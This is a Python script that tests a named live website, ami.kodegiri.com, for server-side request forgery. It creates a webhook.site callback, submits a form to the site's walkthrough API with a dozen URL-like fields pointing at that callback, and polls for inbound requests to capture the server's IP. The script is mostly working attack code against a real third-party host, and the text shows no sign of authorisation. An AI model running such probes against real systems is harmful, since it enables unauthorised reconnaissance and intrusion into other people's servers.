import urllib.request, urllib.error, json, time, ssl
ctx = ssl.create_default_context()
def jreq(url, data=None, method=None, headers=None, timeout=20):
    h={"Content-Type":"application/json","Accept":"application/json"}
    if headers: h.update(headers)
    body=json.dumps(data).encode() if data is not None else None
    r=urllib.request.Request(url,data=body,method=method or ("POST" if data is not None else "GET"),headers=h)
    try:
        with urllib.request.urlopen(r,timeout=timeout,context=ctx) as resp:
            raw=resp.read()
            try: return resp.status,json.loads(raw)
            except: return resp.status,raw[:300]
    except urllib.error.HTTPError as e:
        raw=e.read()
        try: return e.code,json.loads(raw)
        except: return e.code,raw[:300]
    except Exception as e:
        return "ERR",str(e)

# create webhook.site token
st,tok=jreq("https://webhook.site/token",{})
print("webhook token:",st)
uuid=None; hook=None
if isinstance(tok,dict):
    uuid=tok.get("uuid"); hook=tok.get("url") or (f"https://webhook.site/{uuid}" if uuid else None)
print("hook:",hook,"uuid:",uuid)
if not hook:
    print("no webhook, abort"); raise SystemExit

# submit walkthrough with various URL-ish fields
fields={
 "name":"QA SSRF","email":"qa-ssrf9x7q@example.com","company":"QA","industry":"IT","priority":"P","message":"ssrf test",
 "website":hook,"url":hook,"logo":hook,"logoUrl":hook,"companyWebsite":hook,"callback":hook,"webhook":hook,"domain":hook,"link":hook,"image":hook,"avatar":hook
}
st,resp=jreq("https://ami.kodegiri.com/api/walkthrough",fields)
print("walkthrough:",st,resp)

# poll webhook requests
for i in range(8):
    time.sleep(6)
    st,reqs=jreq(f"https://webhook.site/token/{uuid}/requests?sort=asc")
    if isinstance(reqs,dict):
        data=reqs.get("data",[])
        print(f"t+{(i+1)*6}s requests={len(data)}")
        if data:
            for r in data:
                print(" HIT:", r.get("method"), r.get("url"), "| ip:", r.get("ip"))
            break
    else:
        print(f"t+{(i+1)*6}s resp={reqs}")
else:
    print("RESULT: no inbound request (kemungkinan tidak fetch / bukan SSRF)")

